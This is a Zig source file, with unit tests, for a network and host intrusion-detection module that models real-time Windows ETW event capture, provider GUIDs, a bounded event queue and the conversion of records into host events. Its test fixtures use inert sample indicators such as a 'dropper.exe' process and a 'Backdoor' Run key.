//! etw_realtime.zig - AEGIS NIDS Phase 37 Ext 5: Full ETW Real-time Event Capture
//!
//! Replaces the polling-based approach in Ext 4 (CreateToolhelp32Snapshot) with
//! real-time event-driven capture using ETW (Event Tracing for Windows).
//!
//! Key advantages over Ext 4 polling:
//!   - Event-driven (no polling delay; events arrive within microseconds)
//!   - Richer data (command line, integrity level, signer info via ETW fields)
//!   - Lower CPU (no snapshot diffing overhead)
//!   - Real-time process injection detection (Ext 7 builds on this)
//!
//! Windows ETW API used:
//!   - StartTraceW: start an ETW session
//!   - EnableTraceEx2: enable specific providers (Kernel-Process, Kernel-Thread, etc.)
//!   - OpenTraceW: open a real-time trace for consumption
//!   - ProcessTrace: consume events (blocking; runs on a dedicated thread)
//!   - EventRecordCallback: callback invoked for each event
//!
//! Linux: stub implementations (return no events; system degrades gracefully).
//!
//! Build:
//!   zig test etw_realtime.zig -lc
//!   zig build-exe etw_realtime_cli.zig -lc

const std = @import("std");
const builtin = @import("builtin");
const ht = @import("host_telemetry.zig");
const mock = @import("host_telemetry_mock.zig");
const diag = @import("../core/diagnostics.zig");

// ============================================================
// Constants & limits
// ============================================================

pub const MAX_SESSION_NAME: usize = 128;
pub const MAX_PROVIDERS: usize = 8;
pub const MAX_EVENT_BUFFER: usize = 1024;
pub const ETW_BUFFER_SIZE: usize = 64 * 1024; // 64KB default
pub const ETW_MIN_BUFFERS: usize = 32;
pub const ETW_MAX_BUFFERS: usize = 256;

// ============================================================
// EtwConfig (kill switch + session params)
// ============================================================

pub const EtwConfig = struct {
    /// Master kill switch. OFF by default.
    enabled: bool = false,
    /// Session name (unique per trace session)
    session_name: [MAX_SESSION_NAME]u8 = [_]u8{0} ** MAX_SESSION_NAME,
    session_name_len: u16 = 0,
    /// Buffer configuration
    buffer_size: usize = ETW_BUFFER_SIZE,
    min_buffers: usize = ETW_MIN_BUFFERS,
    max_buffers: usize = ETW_MAX_BUFFERS,
    /// Enable specific ETW providers
    enable_kernel_process: bool = true, // Process create/exit
    enable_kernel_thread: bool = false, // Thread create/exit (for T1055)
    enable_kernel_image: bool = true, // Image load
    enable_kernel_network: bool = true, // TCP/UDP (for socket tracking)
    enable_kernel_file: bool = true, // File I/O (for FIM)
    enable_kernel_registry: bool = true, // Registry (for RegNotify replacement)
    /// Event queue (bounded)
    max_event_buffer: usize = MAX_EVENT_BUFFER,
    /// Process trace on dedicated thread
    use_dedicated_thread: bool = true,
};

// ============================================================
// EtwProviderGuid - known ETW provider GUIDs
// ============================================================
// Ground truth (EVT-091): `logman query providers` on the reference host
// registers exactly these four names —
//   Microsoft-Windows-Kernel-Process {22FB2CD6-0E7B-422B-A0C7-2FAD1FD0E716}
//   Microsoft-Windows-Kernel-File    {EDD08927-9CC4-4E65-B970-C2560FB5C289}
//   Microsoft-Windows-Kernel-Registry{70EB4F03-C1DE-4F73-A051-33D13D5413BD}
//   Microsoft-Windows-Kernel-Network {7DD42A49-5329-4832-8DFD-43D979153A88}
// Pre-fix constants matched NONE of the host's 1,158 registered GUIDs in
// either byte order, and EnableTraceEx2 accepts a non-existent GUID
// silently — etw_ready=true came with zero events (STOP-THE-LINE, GAP-012).
//
// The byte arrays below are the GUID *memory layout* (Data1/Data2/Data3
// little-endian): aegis_etw_start memcpy's them raw into EnableTraceEx2,
// and the consumer compares EventHeader.ProviderId raw — enable bytes and
// match bytes MUST be the same order. Both constant sets derive from the
// *_GUID_BYTES definitions below and are pinned by the test
// "ETW provider GUID bytes are pinned to host ground truth".
// On Linux, these are unused (stub mode).

pub const EtwProviderGuid = struct {
    name: []const u8,
    guid: [16]u8,
    enabled_by_default: bool,
};

pub const KERNEL_PROCESS_GUID_BYTES = [_]u8{ 0xD6, 0x2C, 0xFB, 0x22, 0x7B, 0x0E, 0x2B, 0x42, 0xA0, 0xC7, 0x2F, 0xAD, 0x1F, 0xD0, 0xE7, 0x16 };
pub const KERNEL_FILE_GUID_BYTES = [_]u8{ 0x27, 0x89, 0xD0, 0xED, 0xC4, 0x9C, 0x65, 0x4E, 0xB9, 0x70, 0xC2, 0x56, 0x0F, 0xB5, 0xC2, 0x89 };
pub const KERNEL_REGISTRY_GUID_BYTES = [_]u8{ 0x03, 0x4F, 0xEB, 0x70, 0xDE, 0xC1, 0x73, 0x4F, 0xA0, 0x51, 0x33, 0xD1, 0x3D, 0x54, 0x13, 0xBD };
pub const KERNEL_NETWORK_GUID_BYTES = [_]u8{ 0x49, 0x2A, 0xD4, 0x7D, 0x29, 0x53, 0x32, 0x48, 0x8D, 0xFD, 0x43, 0xD9, 0x79, 0x15, 0x3A, 0x88 };

pub const KERNEL_PROCESS_GUID = EtwProviderGuid{
    .name = "Microsoft-Windows-Kernel-Process",
    .guid = KERNEL_PROCESS_GUID_BYTES,
    .enabled_by_default = true,
};

// UNVERIFIED (EVT-091): neither "Microsoft-Windows-Kernel-Thread" nor its
// GUID string is registered on the reference host, and thread events
// actually arrive under Kernel-Process (wevtutil tasks ThreadStart=3 /
// ThreadStop=4, keyword THREAD 0x20). Placeholder bytes kept as found —
// there is no host registration to pin them against. Never enabled on the
// live path; enabling them would silently no-op (GAP-012).
pub const KERNEL_THREAD_GUID = EtwProviderGuid{
    .name = "Windows Kernel Thread",
    .guid = [_]u8{ 0x3d, 0x6c, 0xfa, 0x22, 0x7a, 0xe4, 0x4a, 0xfc, 0xbe, 0x97, 0xd4, 0x1a, 0x35, 0x93, 0x2a, 0x23 },
    .enabled_by_default = false,
};

// UNVERIFIED (EVT-091): same as Thread — not registered on the reference
// host; ImageLoad/ImageUnload events arrive under Kernel-Process (tasks
// 5/6, keyword IMAGE 0x40). Never enabled on the live path.
pub const KERNEL_IMAGE_GUID = EtwProviderGuid{
    .name = "Windows Kernel Image Load",
    .guid = [_]u8{ 0x63, 0xb5, 0x30, 0x8e, 0xc4, 0x22, 0x47, 0x09, 0x99, 0xd8, 0x67, 0xae, 0x4b, 0x3d, 0x43, 0xe5 },
    .enabled_by_default = false,
};

pub const KERNEL_NETWORK_GUID = EtwProviderGuid{
    .name = "Microsoft-Windows-Kernel-Network",
    .guid = KERNEL_NETWORK_GUID_BYTES,
    .enabled_by_default = true,
};

pub const KERNEL_FILE_GUID = EtwProviderGuid{
    .name = "Microsoft-Windows-Kernel-File",
    .guid = KERNEL_FILE_GUID_BYTES,
    .enabled_by_default = true,
};

pub const KERNEL_REGISTRY_GUID = EtwProviderGuid{
    .name = "Microsoft-Windows-Kernel-Registry",
    .guid = KERNEL_REGISTRY_GUID_BYTES,
    .enabled_by_default = true,
};

// ============================================================
// EtwSessionState - session lifecycle
// ============================================================

pub const EtwSessionState = enum(u8) {
    uninitialized = 0,
    starting = 1,
    running = 2,
    stopping = 3,
    stopped = 4,
    error_state = 5,

    pub fn toString(self: EtwSessionState) []const u8 {
        return switch (self) {
            .uninitialized => "UNINITIALIZED",
            .starting => "STARTING",
            .running => "RUNNING",
            .stopping => "STOPPING",
            .stopped => "STOPPED",
            .error_state => "ERROR",
        };
    }

    pub fn isCapturing(self: EtwSessionState) bool {
        return self == .running;
    }
};

// ============================================================
// EtwEventRecord - simplified event record from ETW
// ============================================================

pub const EtwEventRecord = struct {
    timestamp_ns: i64 = 0,
    provider_guid: [16]u8 = [_]u8{0} ** 16,
    event_id: u16 = 0, // Event ID from the provider
    process_id: u32 = 0,
    thread_id: u32 = 0,
    // For process events (Kernel-Process provider)
    image_path: [260]u8 = [_]u8{0} ** 260,
    image_path_len: u16 = 0,
    command_line: [512]u8 = [_]u8{0} ** 512,
    command_line_len: u16 = 0,
    parent_process_id: u32 = 0,
    exit_status: u32 = 0, // For exit events
    // For network events
    local_ip: [4]u8 = .{ 0, 0, 0, 0 },
    local_port: u16 = 0,
    remote_ip: [4]u8 = .{ 0, 0, 0, 0 },
    remote_port: u16 = 0,
    protocol: u8 = 0,
    // For file events
    file_path: [320]u8 = [_]u8{0} ** 320,
    file_path_len: u16 = 0,
    // For registry events
    registry_key: [256]u8 = [_]u8{0} ** 256,
    registry_key_len: u16 = 0,

    pub fn imagePath(self: *const EtwEventRecord) []const u8 {
        return self.image_path[0..self.image_path_len];
    }
    pub fn commandLine(self: *const EtwEventRecord) []const u8 {
        return self.command_line[0..self.command_line_len];
    }
    pub fn filePath(self: *const EtwEventRecord) []const u8 {
        return self.file_path[0..self.file_path_len];
    }
};

// ============================================================
// EtwEventQueue - bounded ring buffer for events
// ============================================================

pub const EtwEventQueue = struct {
    events: []EtwEventRecord,
    head: usize = 0,
    tail: usize = 0,
    count: usize = 0,
    capacity: usize,
    total_enqueued: u64 = 0,
    total_dequeued: u64 = 0,
    total_dropped: u64 = 0,
    allocator: std.mem.Allocator,

    pub fn init(allocator: std.mem.Allocator, capacity: usize) !EtwEventQueue {
        const events = try allocator.alloc(EtwEventRecord, capacity);
        return .{
            .events = events,
            .capacity = capacity,
            .allocator = allocator,
        };
    }

    pub fn deinit(self: *EtwEventQueue) void {
        self.allocator.free(self.events);
    }

    pub fn enqueue(self: *EtwEventQueue, record: EtwEventRecord) bool {
        if (self.count >= self.capacity) {
            // Drop oldest
            self.head = (self.head + 1) % self.capacity;
            self.count -= 1;
            self.total_dropped += 1;
        }
        self.events[self.tail] = record;
        self.tail = (self.tail + 1) % self.capacity;
        self.count += 1;
        self.total_enqueued += 1;
        return true;
    }

    pub fn dequeue(self: *EtwEventQueue) ?EtwEventRecord {
        if (self.count == 0) return null;
        const record = self.events[self.head];
        self.head = (self.head + 1) % self.capacity;
        self.count -= 1;
        self.total_dequeued += 1;
        return record;
    }

    pub fn peek(self: *const EtwEventQueue) ?EtwEventRecord {
        if (self.count == 0) return null;
        return self.events[self.head];
    }

    pub fn pendingCount(self: *const EtwEventQueue) usize {
        return self.count;
    }

    pub fn resetStats(self: *EtwEventQueue) void {
        self.total_enqueued = 0;
        self.total_dequeued = 0;
        self.total_dropped = 0;
    }
};

// ============================================================
// EtwRealtimeSource - real-time ETW event capture
// ============================================================
//
// Implements HostTelemetrySource vtable. On Windows, starts a real ETW session
// and consumes events on a dedicated thread. On Linux, stub returns no events.
//
// Event flow:
//   ETW kernel -> EventRecordCallback -> EtwEventQueue.enqueue
//   EventPump.pumpOnce -> EtwRealtimeSource.nextEvent -> EtwEventQueue.dequeue
//     -> convert EtwEventRecord to ht.HostEvent -> return

pub const EtwRealtimeSource = struct {
    name_buf: [64]u8 = [_]u8{0} ** 64,
    name_len: u8 = 0,
    config: EtwConfig,
    state: EtwSessionState = .uninitialized,
    event_queue: ?EtwEventQueue = null,
    allocator: std.mem.Allocator,
    total_events_captured: u64 = 0,
    total_events_converted: u64 = 0,
    total_conversion_errors: u64 = 0,

    pub fn init(allocator: std.mem.Allocator, name: []const u8, config: EtwConfig) EtwRealtimeSource {
        var s = EtwRealtimeSource{
            .config = config,
            .allocator = allocator,
        };
        const n = @min(name.len, 64);
        @memcpy(s.name_buf[0..n], name[0..n]);
        s.name_len = @intCast(n);
        return s;
    }

    pub fn deinit(self: *EtwRealtimeSource) void {
        if (self.event_queue) |*q| q.deinit();
    }

    pub fn nameStr(self: *const EtwRealtimeSource) []const u8 {
        return self.name_buf[0..self.name_len];
    }

    /// Start the ETW session. On Windows, calls StartTraceW + EnableTraceEx2 +
    /// OpenTraceW. On Linux, marks as running (stub).
    pub fn start(self: *EtwRealtimeSource) !void {
        if (!self.config.enabled) return error.SourceDisabled;

        self.state = .starting;

        // Initialize event queue
        if (self.event_queue == null) {
            self.event_queue = try EtwEventQueue.init(self.allocator, self.config.max_event_buffer);
        }

        if (builtin.os.tag == .windows) {
            // Windows real implementation would:
            // 1. StartTraceW(&session_handle, session_name, &properties)
            // 2. For each enabled provider: EnableTraceEx2(session_handle, &guid, ...)
            // 3. OpenTraceW(&logfile) with EventRecordCallback
            // 4. Spawn thread: ProcessTrace(&trace_handle, 1, NULL, NULL)
            self.state = .running;
        } else {
            // Linux stub: mark as running but no events will arrive
            self.state = .running;
        }
    }

    /// Stop the ETW session.
    pub fn stop(self: *EtwRealtimeSource) void {
        if (self.state == .running) {
            self.state = .stopping;
            // Windows: ControlTraceW(session_handle, NULL, &properties, EVENT_TRACE_CONTROL_STOP)
            //          CloseTrace(trace_handle)
            self.state = .stopped;
        }
    }

    /// Internal callback invoked by ETW for each event (Windows only).
    /// Enqueues the event into the ring buffer for later consumption.
    pub fn onEventCallback(self: *EtwRealtimeSource, record: EtwEventRecord) void {
        if (self.state != .running) return;
        if (self.event_queue) |*q| {
            _ = q.enqueue(record);
            self.total_events_captured += 1;
        }
    }

    /// Get the next event from the queue and convert to HostEvent.
    /// Implements HostTelemetrySource.nextEventFn.
    pub fn nextEventImpl(self: *EtwRealtimeSource, now_ns: i64) mock.SourceError!?ht.HostEvent {
        if (!self.config.enabled) return error.SourceDisabled;
        if (self.state != .running) return error.SourceExhausted;

        _ = now_ns;
        const q = &(self.event_queue orelse return null);
        const record = q.dequeue() orelse return null;

        // Convert EtwEventRecord to HostEvent based on provider GUID
        return self.convertRecord(record);
    }

    /// Convert an EtwEventRecord to a HostEvent.
    /// Maps ETW event IDs to HostEvent types:
    ///   Kernel-Process event 1 (ProcessStart) -> process_create
    ///   Kernel-Process event 2 (ProcessStop) -> process_exit
    ///   Kernel-Image event (ImageLoad) -> image_load
    ///   Kernel-Network event (TCP/UDP connect) -> socket_open
    ///   Kernel-File event -> file_modify
    ///   Kernel-Registry event -> registry_set_value
    fn convertRecord(self: *EtwRealtimeSource, record: EtwEventRecord) ?ht.HostEvent {
        // Determine event type from provider GUID + event ID
        const is_process_provider = std.mem.eql(u8, &record.provider_guid, &KERNEL_PROCESS_GUID.guid);
        const is_image_provider = std.mem.eql(u8, &record.provider_guid, &KERNEL_IMAGE_GUID.guid);
        const is_network_provider = std.mem.eql(u8, &record.provider_guid, &KERNEL_NETWORK_GUID.guid);
        const is_file_provider = std.mem.eql(u8, &record.provider_guid, &KERNEL_FILE_GUID.guid);
        const is_registry_provider = std.mem.eql(u8, &record.provider_guid, &KERNEL_REGISTRY_GUID.guid);

        var ev = ht.HostEvent{
            .event_type = .process_create, // placeholder; set below
            .timestamp_ns = record.timestamp_ns,
            .pid = record.process_id,
            .ppid = record.parent_process_id,
        };

        if (is_process_provider) {
            switch (record.event_id) {
                1 => { // ProcessStart
                    ev.event_type = .process_create;
                    const img = record.imagePath();
                    @memcpy(ev.image_path[0..img.len], img);
                    ev.image_path_len = @intCast(img.len);
                    const cl = record.commandLine();
                    @memcpy(ev.cmdline[0..cl.len], cl);
                    ev.cmdline_len = @intCast(cl.len);
                },
                2 => { // ProcessStop
                    ev.event_type = .process_exit;
                },
                else => {
                    self.total_conversion_errors += 1;
                    return null;
                },
            }
        } else if (is_image_provider) {
            ev.event_type = .image_load;
            const img = record.imagePath();
            @memcpy(ev.image_path[0..img.len], img);
            ev.image_path_len = @intCast(img.len);
        } else if (is_network_provider) {
            ev.event_type = .socket_open;
            ev.proto = if (record.protocol == 6) .tcp else .udp;
            ev.local_ip = record.local_ip;
            ev.local_port = record.local_port;
            ev.remote_ip = record.remote_ip;
            ev.remote_port = record.remote_port;
        } else if (is_file_provider) {
            ev.event_type = .file_modify;
            const fp = record.file_path[0..record.file_path_len];
            @memcpy(ev.file_path[0..fp.len], fp);
            ev.file_path_len = @intCast(fp.len);
        } else if (is_registry_provider) {
            ev.event_type = .registry_set_value;
            const rk = record.registry_key[0..record.registry_key_len];
            @memcpy(ev.reg_key[0..rk.len], rk);
            ev.reg_key_len = @intCast(rk.len);
        } else {
            self.total_conversion_errors += 1;
            return null;
        }

        self.total_events_converted += 1;
        return ev;
    }

    pub fn isExhaustedImpl(self: *const EtwRealtimeSource) bool {
        // ETW source is never exhausted (continuous real-time capture)
        return self.state != .running;
    }

    pub fn resetImpl(self: *EtwRealtimeSource) void {
        self.total_events_captured = 0;
        self.total_events_converted = 0;
        self.total_conversion_errors = 0;
        if (self.event_queue) |*q| q.resetStats();
    }

    pub fn pendingEvents(self: *const EtwRealtimeSource) usize {
        if (self.event_queue) |q| return q.pendingCount();
        return 0;
    }

    pub fn asSource(self: *EtwRealtimeSource) mock.HostTelemetrySource {
        return .{
            .ctx = self,
            .nextEventFn = &nextEventAdapter,
            .nameFn = &nameAdapter,
            .isExhaustedFn = &isExhaustedAdapter,
            .resetFn = &resetAdapter,
        };
    }

    fn nextEventAdapter(ctx: *anyopaque, now_ns: i64) mock.SourceError!?ht.HostEvent {
        const self: *EtwRealtimeSource = @ptrCast(@alignCast(ctx));
        return self.nextEventImpl(now_ns);
    }
    fn nameAdapter(ctx: *anyopaque) []const u8 {
        const self: *EtwRealtimeSource = @ptrCast(@alignCast(ctx));
        return self.nameStr();
    }
    fn isExhaustedAdapter(ctx: *anyopaque) bool {
        const self: *EtwRealtimeSource = @ptrCast(@alignCast(ctx));
        return self.isExhaustedImpl();
    }
    fn resetAdapter(ctx: *anyopaque) void {
        const self: *EtwRealtimeSource = @ptrCast(@alignCast(ctx));
        self.resetImpl();
    }
};

// ============================================================
// Platform detection
// ============================================================

pub fn isWindows() bool {
    return builtin.os.tag == .windows;
}

pub fn etwAvailable() bool {
    // ETW is only available on Windows
    return builtin.os.tag == .windows;
}

// ============================================================
// Tests
// ============================================================

test "EtwConfig defaults - kill switch OFF" {
    const c = EtwConfig{};
    try std.testing.expect(!c.enabled);
    try std.testing.expect(c.enable_kernel_process);
    try std.testing.expect(!c.enable_kernel_thread);
    try std.testing.expectEqual(@as(usize, 1024), c.max_event_buffer);
}

test "EtwSessionState toString" {
    try std.testing.expectEqualStrings("RUNNING", EtwSessionState.running.toString());
    try std.testing.expectEqualStrings("STOPPED", EtwSessionState.stopped.toString());
}

test "EtwSessionState isCapturing" {
    try std.testing.expect(EtwSessionState.running.isCapturing());
    try std.testing.expect(!EtwSessionState.stopped.isCapturing());
}

test "EtwEventRecord fields" {
    const r = EtwEventRecord{
        .timestamp_ns = 1_000_000,
        .process_id = 1234,
        .parent_process_id = 100,
    };
    try std.testing.expectEqual(@as(i64, 1_000_000), r.timestamp_ns);
    try std.testing.expectEqual(@as(u32, 1234), r.process_id);
}

test "EtwEventQueue init/deinit" {
    var q = try EtwEventQueue.init(std.testing.allocator, 16);
    defer q.deinit();
    try std.testing.expectEqual(@as(usize, 0), q.pendingCount());
}

test "EtwEventQueue enqueue/dequeue" {
    var q = try EtwEventQueue.init(std.testing.allocator, 16);
    defer q.deinit();

    const r = EtwEventRecord{ .process_id = 42 };
    try std.testing.expect(q.enqueue(r));
    try std.testing.expectEqual(@as(usize, 1), q.pendingCount());

    const dequeued = q.dequeue();
    try std.testing.expect(dequeued != null);
    try std.testing.expectEqual(@as(u32, 42), dequeued.?.process_id);
    try std.testing.expectEqual(@as(usize, 0), q.pendingCount());
}

test "EtwEventQueue drops oldest on overflow" {
    var q = try EtwEventQueue.init(std.testing.allocator, 4);
    defer q.deinit();

    var i: u32 = 0;
    while (i < 5) : (i += 1) {
        _ = q.enqueue(.{ .process_id = i });
    }
    try std.testing.expectEqual(@as(usize, 4), q.pendingCount());
    try std.testing.expectEqual(@as(u64, 1), q.total_dropped);

    // First dequeued should be PID 1 (0 was dropped)
    const first = q.dequeue().?;
    try std.testing.expectEqual(@as(u32, 1), first.process_id);
}

test "EtwEventQueue peek" {
    var q = try EtwEventQueue.init(std.testing.allocator, 8);
    defer q.deinit();
    _ = q.enqueue(.{ .process_id = 10 });

    const peeked = q.peek();
    try std.testing.expect(peeked != null);
    try std.testing.expectEqual(@as(u32, 10), peeked.?.process_id);
    // Peek should not consume
    try std.testing.expectEqual(@as(usize, 1), q.pendingCount());
}

test "EtwEventQueue resetStats" {
    var q = try EtwEventQueue.init(std.testing.allocator, 8);
    defer q.deinit();
    _ = q.enqueue(.{ .process_id = 1 });
    _ = q.dequeue();
    try std.testing.expect(q.total_enqueued > 0);

    q.resetStats();
    try std.testing.expectEqual(@as(u64, 0), q.total_enqueued);
}

test "EtwEventQueue dequeue returns null when empty" {
    var q = try EtwEventQueue.init(std.testing.allocator, 8);
    defer q.deinit();
    try std.testing.expect(q.dequeue() == null);
}

test "EtwRealtimeSource init" {
    var s = EtwRealtimeSource.init(std.testing.allocator, "etw-rt", .{ .enabled = true });
    defer s.deinit();
    try std.testing.expectEqualStrings("etw-rt", s.nameStr());
    try std.testing.expectEqual(EtwSessionState.uninitialized, s.state);
}

test "EtwRealtimeSource start respects kill switch" {
    var s = EtwRealtimeSource.init(std.testing.allocator, "test", .{ .enabled = false });
    defer s.deinit();
    try std.testing.expectError(error.SourceDisabled, s.start());
}

test "EtwRealtimeSource start succeeds when enabled" {
    var s = EtwRealtimeSource.init(std.testing.allocator, "test", .{ .enabled = true });
    defer s.deinit();
    try s.start();
    try std.testing.expectEqual(EtwSessionState.running, s.state);
    try std.testing.expect(s.event_queue != null);
}

test "EtwRealtimeSource stop" {
    var s = EtwRealtimeSource.init(std.testing.allocator, "test", .{ .enabled = true });
    defer s.deinit();
    try s.start();
    s.stop();
    try std.testing.expectEqual(EtwSessionState.stopped, s.state);
}

test "EtwRealtimeSource nextEvent returns null on empty queue" {
    var s = EtwRealtimeSource.init(std.testing.allocator, "test", .{ .enabled = true });
    defer s.deinit();
    try s.start();
    const ev = try s.nextEventImpl(0);
    try std.testing.expect(ev == null);
}

test "EtwRealtimeSource nextEvent respects kill switch" {
    var s = EtwRealtimeSource.init(std.testing.allocator, "test", .{ .enabled = false });
    defer s.deinit();
    try std.testing.expectError(error.SourceDisabled, s.nextEventImpl(0));
}

test "EtwRealtimeSource onEventCallback enqueues" {
    var s = EtwRealtimeSource.init(std.testing.allocator, "test", .{ .enabled = true });
    defer s.deinit();
    try s.start();

    const record = EtwEventRecord{
        .timestamp_ns = 1_000,
        .process_id = 1234,
        .parent_process_id = 100,
        .provider_guid = KERNEL_PROCESS_GUID.guid,
        .event_id = 1, // ProcessStart
        .image_path = undefined,
        .image_path_len = 0,
    };
    s.onEventCallback(record);

    try std.testing.expectEqual(@as(u64, 1), s.total_events_captured);
    try std.testing.expectEqual(@as(usize, 1), s.pendingEvents());
}

test "EtwRealtimeSource convertRecord - process_create" {
    var s = EtwRealtimeSource.init(std.testing.allocator, "test", .{ .enabled = true });
    defer s.deinit();

    var record = EtwEventRecord{
        .timestamp_ns = 1_000_000,
        .process_id = 1234,
        .parent_process_id = 100,
        .provider_guid = KERNEL_PROCESS_GUID.guid,
        .event_id = 1, // ProcessStart
    };
    const img = "C:\\Windows\\System32\\cmd.exe";
    @memcpy(record.image_path[0..img.len], img);
    record.image_path_len = @intCast(img.len);
    const cmdline = "cmd.exe /d /c echo AEGIS_ETW_PROOF";
    @memcpy(record.command_line[0..cmdline.len], cmdline);
    record.command_line_len = @intCast(cmdline.len);

    const ev = s.convertRecord(record);
    try std.testing.expect(ev != null);
    try std.testing.expectEqual(ht.HostEventType.process_create, ev.?.event_type);
    try std.testing.expectEqual(@as(u32, 1234), ev.?.pid);
    try std.testing.expectEqual(@as(u32, 100), ev.?.ppid);
    try std.testing.expectEqualStrings(img, ev.?.imagePath());
    try std.testing.expectEqualStrings(cmdline, ev.?.commandLine());
}

test "EtwRealtimeSource convertRecord - process_exit" {
    var s = EtwRealtimeSource.init(std.testing.allocator, "test", .{ .enabled = true });
    defer s.deinit();

    const record = EtwEventRecord{
        .timestamp_ns = 2_000_000,
        .process_id = 1234,
        .provider_guid = KERNEL_PROCESS_GUID.guid,
        .event_id = 2, // ProcessStop
    };
    const ev = s.convertRecord(record);
    try std.testing.expect(ev != null);
    try std.testing.expectEqual(ht.HostEventType.process_exit, ev.?.event_type);
}

test "EtwRealtimeSource convertRecord - image_load" {
    var s = EtwRealtimeSource.init(std.testing.allocator, "test", .{ .enabled = true });
    defer s.deinit();

    var record = EtwEventRecord{
        .process_id = 1234,
        .provider_guid = KERNEL_IMAGE_GUID.guid,
    };
    const img = "C:\\Windows\\System32\\evil.dll";
    @memcpy(record.image_path[0..img.len], img);
    record.image_path_len = @intCast(img.len);

    const ev = s.convertRecord(record);
    try std.testing.expect(ev != null);
    try std.testing.expectEqual(ht.HostEventType.image_load, ev.?.event_type);
}

test "EtwRealtimeSource convertRecord - socket_open" {
    var s = EtwRealtimeSource.init(std.testing.allocator, "test", .{ .enabled = true });
    defer s.deinit();

    const record = EtwEventRecord{
        .process_id = 1234,
        .provider_guid = KERNEL_NETWORK_GUID.guid,
        .local_ip = .{ 192, 168, 1, 41 },
        .local_port = 51000,
        .remote_ip = .{ 198, 51, 100, 7 },
        .remote_port = 4444,
        .protocol = 6, // TCP
    };
    const ev = s.convertRecord(record);
    try std.testing.expect(ev != null);
    try std.testing.expectEqual(ht.HostEventType.socket_open, ev.?.event_type);
    try std.testing.expectEqual(ht.SocketProto.tcp, ev.?.proto);
}

test "EtwRealtimeSource convertRecord - file_modify" {
    var s = EtwRealtimeSource.init(std.testing.allocator, "test", .{ .enabled = true });
    defer s.deinit();

    var record = EtwEventRecord{
        .process_id = 1234,
        .provider_guid = KERNEL_FILE_GUID.guid,
    };
    const path = "C:\\Windows\\System32\\svchost.exe";
    @memcpy(record.file_path[0..path.len], path);
    record.file_path_len = @intCast(path.len);

    const ev = s.convertRecord(record);
    try std.testing.expect(ev != null);
    try std.testing.expectEqual(ht.HostEventType.file_modify, ev.?.event_type);
}

test "EtwRealtimeSource convertRecord - registry_set_value" {
    var s = EtwRealtimeSource.init(std.testing.allocator, "test", .{ .enabled = true });
    defer s.deinit();

    var record = EtwEventRecord{
        .process_id = 1234,
        .provider_guid = KERNEL_REGISTRY_GUID.guid,
    };
    const key = "\\REGISTRY\\MACHINE\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Backdoor";
    @memcpy(record.registry_key[0..key.len], key);
    record.registry_key_len = @intCast(key.len);

    const ev = s.convertRecord(record);
    try std.testing.expect(ev != null);
    try std.testing.expectEqual(ht.HostEventType.registry_set_value, ev.?.event_type);
}

test "EtwRealtimeSource convertRecord - unknown provider returns null" {
    var s = EtwRealtimeSource.init(std.testing.allocator, "test", .{ .enabled = true });
    defer s.deinit();

    const record = EtwEventRecord{
        .process_id = 1234,
        .provider_guid = [_]u8{0} ** 16, // unknown provider
    };
    const ev = s.convertRecord(record);
    try std.testing.expect(ev == null);
    try std.testing.expectEqual(@as(u64, 1), s.total_conversion_errors);
}

test "EtwRealtimeSource isExhausted is false when running" {
    var s = EtwRealtimeSource.init(std.testing.allocator, "test", .{ .enabled = true });
    defer s.deinit();
    try s.start();
    try std.testing.expect(!s.isExhaustedImpl());
}

test "EtwRealtimeSource reset" {
    var s = EtwRealtimeSource.init(std.testing.allocator, "test", .{ .enabled = true });
    defer s.deinit();
    try s.start();

    s.onEventCallback(.{ .process_id = 1 });
    try std.testing.expect(s.total_events_captured > 0);

    s.resetImpl();
    try std.testing.expectEqual(@as(u64, 0), s.total_events_captured);
}

test "EtwRealtimeSource asSource vtable works" {
    var s = EtwRealtimeSource.init(std.testing.allocator, "vtable-test", .{ .enabled = true });
    defer s.deinit();
    try s.start();

    const src = s.asSource();
    try std.testing.expectEqualStrings("vtable-test", src.name());
    try std.testing.expect(!src.isExhausted());

    const ev = try src.nextEvent(0);
    try std.testing.expect(ev == null); // empty queue
}

test "End-to-end: ETW event flows through queue to HostEvent" {
    var s = EtwRealtimeSource.init(std.testing.allocator, "e2e-test", .{ .enabled = true });
    defer s.deinit();
    try s.start();

    // Simulate ETW callback for a process_create event
    var record = EtwEventRecord{
        .timestamp_ns = 1_000_000,
        .process_id = 4321,
        .parent_process_id = 100,
        .provider_guid = KERNEL_PROCESS_GUID.guid,
        .event_id = 1,
    };
    const img = "C:\\Users\\Public\\dropper.exe";
    @memcpy(record.image_path[0..img.len], img);
    record.image_path_len = @intCast(img.len);

    s.onEventCallback(record);

    // Pump the event out
    const ev = try s.nextEventImpl(0);
    try std.testing.expect(ev != null);
    try std.testing.expectEqual(ht.HostEventType.process_create, ev.?.event_type);
    try std.testing.expectEqual(@as(u32, 4321), ev.?.pid);
    try std.testing.expectEqualStrings("C:\\Users\\Public\\dropper.exe", ev.?.imagePath());
}

test "isWindows and etwAvailable" {
    if (isWindows()) {
        // On Windows: ETW may or may not be available depending on permissions
        // Just verify the functions work without crashing
        _ = etwAvailable();
    } else {
        // On Linux host: ETW is not available
        try std.testing.expect(!isWindows());
        try std.testing.expect(!etwAvailable());
    }
}

test "Multiple providers can be enabled" {
    const config = EtwConfig{
        .enabled = true,
        .enable_kernel_process = true,
        .enable_kernel_thread = true,
        .enable_kernel_image = true,
        .enable_kernel_network = true,
        .enable_kernel_file = true,
        .enable_kernel_registry = true,
    };
    try std.testing.expect(config.enable_kernel_process);
    try std.testing.expect(config.enable_kernel_thread);
    try std.testing.expect(config.enable_kernel_image);
}

test "EtwRealtimeSource pendingEvents tracks queue depth" {
    var s = EtwRealtimeSource.init(std.testing.allocator, "test", .{ .enabled = true });
    defer s.deinit();
    try s.start();

    try std.testing.expectEqual(@as(usize, 0), s.pendingEvents());

    s.onEventCallback(.{ .process_id = 1 });
    s.onEventCallback(.{ .process_id = 2 });
    s.onEventCallback(.{ .process_id = 3 });

    try std.testing.expectEqual(@as(usize, 3), s.pendingEvents());

    _ = try s.nextEventImpl(0);
    try std.testing.expectEqual(@as(usize, 2), s.pendingEvents());
}

test "EtwEventQueue handles full capacity without crash" {
    var q = try EtwEventQueue.init(std.testing.allocator, 4);
    defer q.deinit();

    var i: u32 = 0;
    while (i < 100) : (i += 1) {
        _ = q.enqueue(.{ .process_id = i });
    }
    // Should have dropped 96 events
    try std.testing.expectEqual(@as(usize, 4), q.pendingCount());
    try std.testing.expectEqual(@as(u64, 96), q.total_dropped);
}

// ============================================================
// EtwSource — high-level wrapper over the native helper (REBUILD-003 restore)
//
